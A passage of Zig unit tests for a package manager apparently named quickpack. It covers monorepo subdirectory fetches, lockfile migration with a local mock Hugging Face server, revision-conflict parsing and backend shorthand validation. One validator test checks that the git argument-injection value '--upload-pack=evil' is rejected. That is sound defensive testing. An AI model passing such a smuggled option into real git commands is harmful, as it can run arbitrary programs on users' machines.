        const dir = try std.fmt.allocPrint(alloc, "repo/packages/{s}", .{name});
        defer alloc.free(dir);
        try tmp.dir.createDirPath(io, dir);
        const file = try std.fmt.allocPrint(alloc, "{s}/data.txt", .{dir});
        defer alloc.free(file);
        try tmp.dir.writeFile(io, .{ .sub_path = file, .data = name });
    }
    try tmp.dir.writeFile(io, .{ .sub_path = "repo/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo/quickpack.yaml", .data = "package:\n  name: mono\n  version: 0.1.0\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo/packages/demo/quickpack.yaml", .data = "package:\n  name: demo\n  version: 0.1.0\n  header: demo.h\n" });

    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_args = &.{ "init", "-q", repo_dir }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_dir, .git_args = &.{ "add", "." }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "commit", "-qm", "init" },
        .ceiling_dir = ".",
    });
    var head = try tools_mod.run(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_dir, .git_args = &.{ "rev-parse", "HEAD" }, .ceiling_dir = "." });
    defer head.deinit(alloc);
    const commit = std.mem.trim(u8, head.stdout, " \t\r\n");

    const real_repo = try std.Io.Dir.cwd().realPathFileAlloc(io, repo_dir, alloc);
    defer alloc.free(real_repo);
    const instead_key = try std.fmt.allocPrint(alloc, "url.file://{s}.insteadOf", .{real_repo});
    defer alloc.free(instead_key);
    var env_map: std.StringHashMapUnmanaged([]const u8) = .empty;
    defer env_map.deinit(alloc);
    try env_map.put(alloc, "PATH", try hostPathForTest());
    try env_map.put(alloc, "GIT_CONFIG_COUNT", "1");
    try env_map.put(alloc, "GIT_CONFIG_KEY_0", instead_key);
    try env_map.put(alloc, "GIT_CONFIG_VALUE_0", "https://github.com/fixture/mono.git");

    const Case = struct { store: []const u8, files: []const []const u8, adapter: bool = false, err: ?fetcher.FetchError = null };
    var first: ?manifest.LockEntry = null;
    defer if (first) |*e| e.deinit(alloc);
    for ([_]Case{
        .{ .store = "one", .files = &.{ "LICENSE", "packages/demo", "packages/near" } },
        .{ .store = "two", .files = &.{ "packages/near", "packages/demo", "LICENSE" } },
        .{ .store = "own-adapter", .files = &.{ "packages/demo", "packages/near" }, .adapter = true },
        .{ .store = "no-cover", .files = &.{ "LICENSE", "packages/near" }, .err = fetcher.FetchError.InvalidSubdir },
        .{ .store = "same-start", .files = &.{"packages/dem"}, .err = fetcher.FetchError.InvalidSubdir },
        .{ .store = "missing", .files = &.{ "packages/demo", "packages/gone" }, .err = fetcher.FetchError.Exited },
    }) |case| {
        errdefer std.debug.print("case: {s}\n", .{case.store});
        const store_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/{s}", .{ &tmp.sub_path, case.store });
        defer alloc.free(store_dir);
        // The dependency key is an alias: a commit declares no package name to compare with.
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "alias"),
            .kind = .lib,
            .source = .github,
            .repo = try alloc.dupe(u8, "fixture/mono"),
            .rev = try alloc.dupe(u8, commit),
            .subdir = try alloc.dupe(u8, "packages/demo"),
        };
        defer dep.deinit(alloc);
        for (case.files) |rel| {
            const copy = try alloc.dupe(u8, rel);
            errdefer alloc.free(copy);
            try dep.files.append(alloc, copy);
        }
        if (case.adapter) dep.adapter_overlay = try adapter.AdapterOverlay.parseFromYaml(alloc, "adapter:\n  kind: raw_asset\n");

        const got = fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
            .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "linux", .arch = "x86_64" },
            .allow_resolution = true,
            .github_api_url = "off",
            .store_root = store_dir,
            .tool_env = tools_mod.EnvLookup.fromMap(&env_map),
        });
        if (case.err) |want| {
            try std.testing.expectError(want, got);
            continue;
        }
        var entry = try got;
        errdefer entry.deinit(alloc);
        try std.testing.expectEqualStrings(commit, entry.commit.?);

        const pkg_rel = try std.fmt.allocPrint(alloc, "{s}/libs/alias", .{case.store});
        defer alloc.free(pkg_rel);
        var pkg = try tmp.dir.openDir(io, pkg_rel, .{});
        defer pkg.close(io);
        if (case.adapter) {
            // The consumer's adapter gets the package folder, as for a release closure.
            try pkg.access(io, "data.txt", .{});
            try std.testing.expectError(error.FileNotFound, pkg.access(io, "packages", .{}));
            entry.deinit(alloc);
            continue;
        }
        try pkg.access(io, "packages/near/data.txt", .{});
        try std.testing.expectError(error.FileNotFound, pkg.access(io, "packages/other", .{}));
        try std.testing.expectEqualStrings("monorepo_closure", entry.adapter.?);
        try std.testing.expect(!std.mem.eql(u8, entry.source_sha256.?, entry.prepared_sha256.?));

        // The package's own manifest is in effect, not the one at the root of the repository.
        const pkg_path = try std.fmt.allocPrint(alloc, "{s}/libs/alias", .{store_dir});
        defer alloc.free(pkg_path);
        var pm = (try dep_manifest.installedManifestAt(alloc, pkg_path, &entry)).?;
        defer pm.deinit();
        try std.testing.expectEqualStrings("demo", pm.name);
        try std.testing.expectEqualStrings("packages/demo/demo.h", pm.package_header.?);

        if (first) |*one| {
            try std.testing.expectEqualStrings(one.source_sha256.?, entry.source_sha256.?);
            try std.testing.expectEqualStrings(one.prepared_sha256.?, entry.prepared_sha256.?);
            entry.deinit(alloc);
        } else first = entry;
    }
}

test "slot-identity PR2: Decision 10 version+rev/tag parse refusals, semver listing helpers, and v3 suffix check" {
    const alloc = std.testing.allocator;

    // Decision 10: manifest and adapter refuse version + rev (or tag) at parse time.
    try std.testing.expectError(
        error.ConflictingRevision,
        manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: m25
            \\libs:
            \\  x:
            \\    source: github
            \\    repo: o/x
            \\    version: "^1.0"
            \\    rev: main
            \\
        ),
    );
    try std.testing.expectError(
        error.ConflictingRevision,
        manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: m25
            \\libs:
            \\  x:
            \\    source: github
            \\    repo: o/x
            \\    version: "^1.0"
            \\    tag: v1.0.0
            \\
        ),
    );
    try std.testing.expectError(
        error.ConflictingRevision,
        adapter.AdapterOverlay.parseFromYaml(alloc,
            \\kind: cmake
            \\extra_deps:
            \\  x:
            \\    source: github
            \\    repo: o/x
            \\    version: "^1.0"
            \\    rev: main
            \\
        ),
    );
    // Shorthand `@ref` combined with explicit `version` or `rev` must fail across adapter and manifest.
    try std.testing.expectError(
        error.ConflictingRevision,
        adapter.AdapterOverlay.parseFromYaml(alloc,
            \\kind: cmake
            \\extra_deps:
            \\  x:
            \\    source: "github:o/x@v1.0.0"
            \\    version: "^1.0"
            \\
        ),
    );
    try std.testing.expectError(
        error.ConflictingRevision,
        adapter.AdapterOverlay.parseFromYaml(alloc,
            \\kind: cmake
            \\extra_deps:
            \\  x:
            \\    source: "github:o/x@v1.0.0"
            \\    rev: v1.3.0
            \\
        ),
    );
    try std.testing.expectError(
        error.ConflictingRevision,
        manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: m25
            \\libs:
            \\  x:
            \\    source: "github:o/x@v1.0.0"
            \\    rev: v1.3.0
            \\
        ),
    );
    // Shorthand without `@ref` fills a default rev (`ref_from_default = true`), so explicit
    // `version` or `rev` replaces the default across adapter `extra_deps`.
    {
        var ao_ver = try adapter.AdapterOverlay.parseFromYaml(alloc,
            \\kind: cmake
            \\extra_deps:
            \\  x:
            \\    source: "github:o/x"
            \\    version: "^1.0"
            \\
        );
        defer ao_ver.deinit(alloc);
        try std.testing.expectEqual(@as(usize, 1), ao_ver.extra_deps.items.len);
        const ed_ver = &ao_ver.extra_deps.items[0];
        try std.testing.expectEqualStrings("o/x", ed_ver.repo.?);
        try std.testing.expectEqualStrings("^1.0", ed_ver.version.?);
        try std.testing.expect(ed_ver.rev == null);

        var ao_rev = try adapter.AdapterOverlay.parseFromYaml(alloc,
            \\kind: cmake
            \\extra_deps:
            \\  x:
            \\    source: "github:o/x"
            \\    rev: v1.3.0
            \\
        );
        defer ao_rev.deinit(alloc);
        try std.testing.expectEqual(@as(usize, 1), ao_rev.extra_deps.items.len);
        const ed_rev = &ao_rev.extra_deps.items[0];
        try std.testing.expectEqualStrings("o/x", ed_rev.repo.?);
        try std.testing.expect(ed_rev.version == null);
        try std.testing.expectEqualStrings("v1.3.0", ed_rev.rev.?);
    }
    // hf:// shorthand without @ref fills default rev (`ref_from_default = true`), so explicit
    // `version:` is accepted (clearing default rev), while `hf://org/model@main` + `version:`
    // is refused with ConflictingRevision.
    {
        var m_hf_ver = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: m25_hf
            \\weights:
            \\  model:
            \\    source: "hf://org/model"
            \\    version: "^1.0"
            \\
        );
        defer m_hf_ver.deinit();
        const d_hf = m_hf_ver.findDepConst("model").?;
        try std.testing.expectEqualStrings("^1.0", d_hf.version.?);
        try std.testing.expect(d_hf.rev == null);
        try std.testing.expect(!d_hf.ref_from_default);

        var dep_add = try manifest.parseShorthandSpec(alloc, "hf://org/model", "model", .weight);
        defer dep_add.deinit(alloc);
        try std.testing.expect(dep_add.ref_from_default);
        try manifest.applyExplicitSelectors(alloc, &dep_add.version, &dep_add.rev, &dep_add.ref_from_default, "^1", null, null);
        try std.testing.expectEqualStrings("^1", dep_add.version.?);
        try std.testing.expect(dep_add.rev == null);
        try std.testing.expect(!dep_add.ref_from_default);

        try std.testing.expectError(
            error.ConflictingRevision,
            manifest.Manifest.parseFromYaml(alloc,
                \\package:
                \\  name: m25_hf_explicit
                \\weights:
                \\  model:
                \\    source: "hf://org/model@main"
                \\    version: "^1.0"
                \\
            ),
        );

        // Explicit hf://@<ref> (even SemVer-shaped like @1.0.0) stays a literal HF revision,
        // never reclassified as a SemVer range, and empty @ is refused with InvalidSpec.
        var dep_hf_lit = try manifest.parseShorthandSpec(alloc, "hf://org/model@1.0.0", "model", .weight);
        defer dep_hf_lit.deinit(alloc);
        try std.testing.expectEqualStrings("1.0.0", dep_hf_lit.rev.?);
        try std.testing.expect(dep_hf_lit.version == null);
        try std.testing.expect(!dep_hf_lit.ref_from_default);
        try std.testing.expectError(error.InvalidSpec, manifest.parseShorthandSpec(alloc, "hf://org/model@", "model", .weight));
    }

    // Decision 11 helper: isShortCommitSha accepts 4..39 and 41..63 hex, rejects full 40/64 and non-hex.
    try std.testing.expect(semver.isShortCommitSha("deadbeef"));
    try std.testing.expect(semver.isShortCommitSha("1234567"));
    try std.testing.expect(!semver.isShortCommitSha("1111111111111111111111111111111111111111"));
    try std.testing.expect(!semver.isShortCommitSha("1111111111111111111111111111111111111111111111111111111111111111"));
    try std.testing.expect(!semver.isShortCommitSha("main"));
    try std.testing.expect(!semver.isShortCommitSha("v1.0.0"));

    // selectTagForCommits restricts selection to allowed commit SHAs.
    const sha_head = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const sha_tag_obj = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
    const sha_v130 = "cccccccccccccccccccccccccccccccccccccccc";
    const sha_v150 = "dddddddddddddddddddddddddddddddddddddddd";
    const listing =
        sha_head ++ "\tHEAD\n" ++
        sha_head ++ "\trefs/heads/main\n" ++
        sha_tag_obj ++ "\trefs/tags/v1.3.0\n" ++
        sha_v130 ++ "\trefs/tags/v1.3.0^{}\n" ++
        sha_v150 ++ "\trefs/tags/v1.5.0\n";

    var m_restricted = (try semver.selectTagForCommits(alloc, listing, &.{"^1.0.0"}, &.{"x"}, &.{sha_v130}, &.{})).?;
    defer m_restricted.deinit(alloc);
    try std.testing.expectEqualStrings("v1.3.0", m_restricted.tag);
    try std.testing.expectEqualStrings(sha_v130, m_restricted.commit_sha);
    try std.testing.expect((try semver.selectTagForCommits(alloc, listing, &.{"^1.0.0"}, &.{"x"}, &.{sha_head}, &.{})) == null);

    // v3 suffixed slot name validation accepts matching slot key and refuses mismatched suffix.
    const sha64 = "1111111111111111111111111111111111111111111111111111111111111111";
    const base_id = manifest.BASE_INPUTS_PREFIX ++ sha64;
    const sk = manifest.slotKeyDigest(base_id, sha_v130);
    var slot_buf: [128]u8 = undefined;
    const valid_slot = try manifest.formatSuffixedSlotName(&slot_buf, "x", sk);
    const good_suffixed_v3 = try std.fmt.allocPrint(alloc,
        \\version: 3
        \\resolution: null
        \\packages:
        \\  b:
        \\    kind: libs
        \\    source: path
        \\    resolved: path:./b
        \\    base_identity_sha256: "{s}"
        \\    install_path: .quickpack/libs/b
        \\    sha256: "sha256-tree-v2:{s}"
        \\    edges:
        \\      - from: root:demo
        \\        want: head
        \\  {s}:
        \\    kind: libs
        \\    source: github
        \\    resolved: git+https://github.com/o/x.git
        \\    base_identity_sha256: "{s}"
        \\    commit: {s}
        \\    install_path: .quickpack/libs/{s}
        \\    sha256: "sha256-tree-v2:{s}"
        \\    edges:
        \\      - from: b
        \\        want: "^1.0"
        \\        tag: v1.3.0
        \\
    , .{ base_id, sha64, valid_slot, base_id, sha_v130, valid_slot, sha64 });
    defer alloc.free(good_suffixed_v3);
    var parsed_good = try manifest.Lockfile.decodeForReader(alloc, good_suffixed_v3);
    defer parsed_good.deinit();
    try std.testing.expect(parsed_good.findEntry(valid_slot) != null);

    // Transitive edge `from` that names no slot in the lockfile must fail closed.
    const ghost_from_v3 = try std.fmt.allocPrint(alloc,
        \\version: 3
        \\resolution: null
        \\packages:
        \\  {s}:
        \\    kind: libs
        \\    source: github
        \\    resolved: git+https://github.com/o/x.git
        \\    base_identity_sha256: "{s}"
        \\    commit: {s}
        \\    install_path: .quickpack/libs/{s}
        \\    sha256: "sha256-tree-v2:{s}"
        \\    edges:
        \\      - from: ghost
        \\        want: "^1.0"
        \\        tag: v1.3.0
        \\
    , .{ valid_slot, base_id, sha_v130, valid_slot, sha64 });
    defer alloc.free(ghost_from_v3);
    try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, ghost_from_v3));

    // Oversized (>64-char) commit on a suffixed v3 lock slot must fail closed with InvalidLockfile
    // (never overflow stack in ReleaseFast) and slotKeyDigest must safely hash long inputs.
    const long_commit = try alloc.alloc(u8, 5000);
    defer alloc.free(long_commit);
    @memset(long_commit, 'a');
    const long_commit_v3 = try std.fmt.allocPrint(alloc,
        \\version: 3
        \\resolution: null
        \\packages:
        \\  {s}:
        \\    kind: libs
        \\    source: github
        \\    resolved: git+https://github.com/o/x.git
        \\    base_identity_sha256: "{s}"
        \\    commit: "{s}"
        \\    install_path: .quickpack/libs/{s}
        \\    sha256: "sha256-tree-v2:{s}"
        \\    edges:
        \\      - from: root:demo
        \\        want: "^1.0"
        \\        tag: v1.3.0
        \\
    , .{ valid_slot, base_id, long_commit, valid_slot, sha64 });
    defer alloc.free(long_commit_v3);
    try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, long_commit_v3));
    const sk_long_lower = manifest.slotKeyDigest(base_id, long_commit);
    @memset(long_commit, 'A');
    const sk_long_upper = manifest.slotKeyDigest(base_id, long_commit);
    try std.testing.expectEqualSlices(u8, &sk_long_lower, &sk_long_upper);
}

test "slot-identity PR2 Group 6: full-SHA hf pin survives v2->v3 migration via local hf_api_base" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const commit_a = "1111111111111111111111111111111111111111";
    const port_file = try std.fmt.allocPrint(alloc, "{s}/port.txt", .{root});
    defer alloc.free(port_file);
    const server_py = try std.fmt.allocPrint(alloc, "{s}/hf_mig_server.py", .{root});
    defer alloc.free(server_py);

    const script =
        \\import hashlib, http.server, json, os, socketserver, sys
        \\port_file = sys.argv[1]
        \\COMMIT_A = "1111111111111111111111111111111111111111"
        \\LIC = b"SPDX-License-Identifier" b": MIT\n"
        \\GOOD = b"hf-mig-weights\n"
        \\GOOD_SHA = hashlib.sha256(GOOD).hexdigest()
        \\class H(http.server.BaseHTTPRequestHandler):
        \\    def log_message(self, fmt, *args): pass
        \\    def send_raw(self, code, data, ctype="application/octet-stream"):
        \\        self.send_response(code)
        \\        self.send_header("Content-Type", ctype)
        \\        self.send_header("Content-Length", str(len(data)))
        \\        self.end_headers()
        \\        self.wfile.write(data)
        \\    def do_GET(self):
        \\        p = self.path.split("?", 1)[0]
        \\        if p == f"/api/models/org/mig/tree/{COMMIT_A}":
        \\            body = [
        \\                {"type": "file", "path": "LICENSE"},
        \\                {"type": "file", "path": "model.bin", "lfs": {"oid": GOOD_SHA}},
        \\            ]
        \\            return self.send_raw(200, json.dumps(body).encode(), "application/json")
        \\        if p == f"/org/mig/resolve/{COMMIT_A}/LICENSE":
        \\            return self.send_raw(200, LIC)
        \\        if p == f"/org/mig/resolve/{COMMIT_A}/model.bin":
        \\            return self.send_raw(200, GOOD)
        \\        return self.send_raw(404, b"not found")
        \\class FastHTTPServer(http.server.ThreadingHTTPServer):
        \\    def server_bind(self):
        \\        socketserver.TCPServer.server_bind(self)
        \\        self.server_name = "127.0.0.1"
        \\        self.server_port = self.server_address[1]
        \\srv = FastHTTPServer(("127.0.0.1", 0), H)
        \\with open(port_file + ".tmp", "w") as f:
        \\    f.write(str(srv.server_address[1]) + "\n")
        \\os.replace(port_file + ".tmp", port_file)
        \\srv.serve_forever()
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "hf_mig_server.py", .data = script });

    var child = try std.process.spawn(io, .{
        .argv = &.{ "python3", server_py, port_file },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .inherit,
    });
    defer child.kill(io);

    const port = try test_port.waitForPortFile(alloc, io, port_file);
    const base_url = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}", .{port});
    defer alloc.free(base_url);

    // Start from a checked-in v2 lockfile with a full-SHA hf pin.
    const v2_yaml =
        \\version: 2
        \\resolution: "0000000000000000000000000000000000000000000000000000000000000000"
        \\packages:
        \\  hf_w:
        \\    kind: weights
        \\    source: hf
        \\    resolved: "hf://org/mig@1111111111111111111111111111111111111111"
        \\    commit: "1111111111111111111111111111111111111111"
        \\    git_ref: "1111111111111111111111111111111111111111"
        \\    install_path: .quickpack/weights/hf_w
        \\    sha256: "sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        \\    required_by:
        \\      - hfapp
        \\
    ;
    var lf = try manifest.Lockfile.decodeForReader(alloc, v2_yaml);
    defer lf.deinit();
    try std.testing.expectEqual(@as(?u8, 2), lf.legacy_version);

    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: hfapp
        \\  version: 0.1.0
        \\weights:
        \\  hf_w:
        \\    source: hf
        \\    repo: org/mig
        \\    rev: "1111111111111111111111111111111111111111"
        \\
    );
    defer m.deinit();

    // Replay preflight refuses v2 lock with LegacyLockfile.
    const resolution = @import("resolution.zig");
    var dummy_sec: manifest.LockSection = .{
        .key = try alloc.dupe(u8, "metal/macos/arm64"),
        .backend = try alloc.dupe(u8, "metal"),
        .os = try alloc.dupe(u8, "macos"),
        .arch = try alloc.dupe(u8, "arm64"),
    };
    defer dummy_sec.deinit(alloc);
    const dummy_triple: manifest.TargetTriple = .{ .backend = "metal", .os = "macos", .arch = "arm64" };
    try std.testing.expectError(
        error.LegacyLockfile,
        resolution.preflight(io, &lf, &dummy_sec, &m, dummy_triple, "0000000000000000000000000000000000000000000000000000000000000000".*, false, null, false),
    );

    // Resolution (`qpk lock`) migrates v2 -> v4 and preserves the full-SHA hf pin.
    const store_dir = try std.fmt.allocPrint(alloc, "{s}/store_hf_mig", .{root});
    defer alloc.free(store_dir);
    const n = try fetcher.installManifestDeps(alloc, io, &m, &lf, &.{}, "metal", .{
        .store_root = store_dir,
        .hf_api_base = base_url,
        .allow_resolution = true,
        .target_triple = dummy_triple,
    });
    try std.testing.expectEqual(@as(usize, 1), n);
    try std.testing.expect(!lf.isLegacy());
    const entry = lf.sections.items[0].findEntry("hf_w").?;
    try std.testing.expectEqualStrings(commit_a, entry.commit.?);
    try std.testing.expectEqualStrings("hf://org/mig", entry.resolved);
    try std.testing.expectEqual(@as(usize, 1), entry.edges.items.len);
    try std.testing.expectEqualStrings("root:hfapp", entry.edges.items[0].from);
    try std.testing.expectEqualStrings("rev:" ++ commit_a, entry.edges.items[0].want);

    const v5_bytes = try lf.serialize(alloc);
    defer alloc.free(v5_bytes);
    try std.testing.expect(std.mem.indexOf(u8, v5_bytes, "version: 5\n") != null);
    var lf_rt = try manifest.Lockfile.decodeForReader(alloc, v5_bytes);
    defer lf_rt.deinit();
    try std.testing.expectEqualStrings(commit_a, lf_rt.sections.items[0].findEntry("hf_w").?.commit.?);
}

test "baseIdentityDigest matches installer effectiveAdapter precedence and extra_deps total order" {
    const alloc = std.testing.allocator;

    // 1. Same adapter_recipe with different adapter_overlay builds -> distinct digests;
    //    overlay takes precedence over adapter_recipe (matching fetcher installer view).
    var dep_a = manifest.DepSpec{
        .name = try alloc.dupe(u8, "my_lib"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/repo"),
        .adapter_recipe = try alloc.dupe(u8, "cmake"),
        .adapter_overlay = .{
            .build = try alloc.dupe(u8, "cmake-a"),
        },
    };
    defer dep_a.deinit(alloc);

    var dep_a_ov_only = manifest.DepSpec{
        .name = try alloc.dupe(u8, "my_lib"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/repo"),
        .adapter_overlay = .{
            .build = try alloc.dupe(u8, "cmake-a"),
        },
    };
    defer dep_a_ov_only.deinit(alloc);

    var dep_b = manifest.DepSpec{
        .name = try alloc.dupe(u8, "my_lib"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/repo"),
        .adapter_recipe = try alloc.dupe(u8, "cmake"),
        .adapter_overlay = .{
            .build = try alloc.dupe(u8, "cmake-b"),
        },
    };
    defer dep_b.deinit(alloc);

    var dep_no_ov = manifest.DepSpec{
        .name = try alloc.dupe(u8, "my_lib"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/repo"),
        .adapter_recipe = try alloc.dupe(u8, "cmake"),
    };
    defer dep_no_ov.deinit(alloc);

    const d_a = try manifest.baseIdentityDigest(alloc, &dep_a);
    const d_a_ov_only = try manifest.baseIdentityDigest(alloc, &dep_a_ov_only);
    const d_b = try manifest.baseIdentityDigest(alloc, &dep_b);
    const d_no_ov = try manifest.baseIdentityDigest(alloc, &dep_no_ov);

    try std.testing.expectEqualSlices(u8, &d_a, &d_a_ov_only);
    try std.testing.expect(!std.mem.eql(u8, &d_a, &d_b));
    try std.testing.expect(!std.mem.eql(u8, &d_a, &d_no_ov));
    try std.testing.expect(!std.mem.eql(u8, &d_b, &d_no_ov));

    // 2. The order of extra_deps does not change the digest.
    var ed1: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shared_a"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/shared"),
        .subdir = try alloc.dupe(u8, "sub/a"),
        .version = try alloc.dupe(u8, "^1.0.0"),
        .build_cmd = try .fromShellAlloc(alloc, "make a"),
    };
    defer ed1.deinit(alloc);
    var ed2: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shared_b"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/shared"),
        .subdir = try alloc.dupe(u8, "sub/a"),
        .rev = try alloc.dupe(u8, "0123456789abcdef0123456789abcdef01234567"),
        .build_cmd = try .fromShellAlloc(alloc, "make b"),
    };
    defer ed2.deinit(alloc);

    var dep_ord_12 = manifest.DepSpec{
        .name = try alloc.dupe(u8, "parent"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/parent"),
        .adapter_overlay = .{},
    };
    defer dep_ord_12.deinit(alloc);
    try dep_ord_12.adapter_overlay.?.extra_deps.append(alloc, try ed1.clone(alloc));
    try dep_ord_12.adapter_overlay.?.extra_deps.append(alloc, try ed2.clone(alloc));

    var dep_ord_21 = manifest.DepSpec{
        .name = try alloc.dupe(u8, "parent"),
        .kind = .lib,
        .source = .github,
        .repo = try alloc.dupe(u8, "org/parent"),
        .adapter_overlay = .{},
    };
    defer dep_ord_21.deinit(alloc);
    try dep_ord_21.adapter_overlay.?.extra_deps.append(alloc, try ed2.clone(alloc));
    try dep_ord_21.adapter_overlay.?.extra_deps.append(alloc, try ed1.clone(alloc));

    const d_12 = try manifest.baseIdentityDigest(alloc, &dep_ord_12);
    const d_21 = try manifest.baseIdentityDigest(alloc, &dep_ord_21);
    try std.testing.expectEqualSlices(u8, &d_12, &d_21);
}

test "#775: backend:* shorthands refuse non-backend kinds and allow YAML files/entrypoints overrides" {
    const alloc = std.testing.allocator;

    const bad_kinds = [_]manifest.DepKind{ .lib, .kernel, .weight, .model, .asset };
    for (bad_kinds) |k| {
        try std.testing.expectError(error.InvalidKind, manifest.parseShorthandSpec(alloc, "backend:metal", null, k));
        try std.testing.expectError(error.InvalidKind, manifest.parseShorthandSpec(alloc, "backend:cuda", null, k));
    }

    // YAML under non-backend sections must also fail closed.
    try std.testing.expectError(error.InvalidKind, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\libs:
        \\  quickmetal: "backend:metal"
        \\
    ));
    try std.testing.expectError(error.InvalidKind, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\kernels:
        \\  quickcuda:
        \\    source: "backend:cuda"
        \\
    ));

    // YAML `source: "backend:metal"` may override `files:` and `entrypoints.metal` cleanly.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: demo
            \\  version: 0.1.0
            \\backends:
            \\  quickmetal:
            \\    source: "backend:metal"
            \\    files:
            \\      - build.zig
            \\      - src
            \\    entrypoints:
            \\      metal:
            \\        library: zig-out/lib/custom_metal.dylib
            \\        symbol: qs_backend_plugin_init_v3
            \\
        );
        defer m.deinit();
        try std.testing.expectEqual(@as(usize, 1), m.deps.items.len);
        const dep = &m.deps.items[0];
        try std.testing.expectEqual(manifest.DepKind.backend, dep.kind);
        try std.testing.expectEqual(@as(usize, 2), dep.files.items.len);
        try std.testing.expectEqualStrings("build.zig", dep.files.items[0]);
        try std.testing.expectEqualStrings("src", dep.files.items[1]);
        const ep = dep.entrypoints.get("metal") orelse return error.TestUnexpectedResult;
        try std.testing.expectEqualStrings("zig-out/lib/custom_metal.dylib", ep.library);
    }

    // `endpoint_overrides:`-only override on `source: "backend:metal"` replaces the default `metal` entrypoint cleanly.
    {
        var m_eo = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: demo
            \\  version: 0.1.0
            \\backends:
            \\  quickmetal:
            \\    source: "backend:metal"
            \\    endpoint_overrides:
            \\      metal:
            \\        library: zig-out/lib/override_metal.dylib
            \\        symbol: qs_backend_plugin_init_v3
            \\
        );
        defer m_eo.deinit();
        const dep = m_eo.deps.items[0];
        const ep = dep.entrypoints.get("metal") orelse return error.TestUnexpectedResult;
        try std.testing.expectEqualStrings("zig-out/lib/override_metal.dylib", ep.library);
    }

    // Duplicate `metal` across both `entrypoints:` and `endpoint_overrides:` still fails closed.
    try std.testing.expectError(error.DuplicateEndpoint, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\backends:
        \\  quickmetal:
        \\    source: "backend:metal"
        \\    entrypoints:
        \\      metal:
        \\        library: zig-out/lib/a.dylib
        \\        symbol: qs_backend_plugin_init_v3
        \\    endpoint_overrides:
        \\      metal:
        \\        library: zig-out/lib/b.dylib
        \\        symbol: qs_backend_plugin_init_v3
        \\
    ));
}

test "manifest: isValidHostMetalBackendRev single owner accepts main and full SHAs only" {
    try std.testing.expect(manifest.isValidHostMetalBackendRev("main"));
    try std.testing.expect(manifest.isValidHostMetalBackendRev("0123456789abcdef0123456789abcdef01234567"));
    try std.testing.expect(manifest.isValidHostMetalBackendRev("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev(""));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("   "));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev(" main "));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("abcdef"));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("abc1234"));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("^0.1.0"));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("--upload-pack=evil"));
    try std.testing.expect(!manifest.isValidHostMetalBackendRev("foo bar"));
    try std.testing.expect(manifest.isValidHostMetalBackendRev(manifest.defaultMetalBackendRev()));
}

test "quickpack.entrypoints (#786): selectBuildCommand follows canonical entrypoint precedence" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const pkg_yaml =
        \\package:
        \\  name: ep786_pkg
        \\  version: 0.1.0
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/libpkg_metal.dylib
        \\    symbol: qs_pkg_metal
        \\    build: zig build pkg-metal
        \\  default:
        \\    library: zig-out/lib/libpkg_default.dylib
        \\    symbol: qs_pkg_default
        \\    build: zig build pkg-default
        \\
    ;
    try tmp.dir.createDirPath(io, "dep");
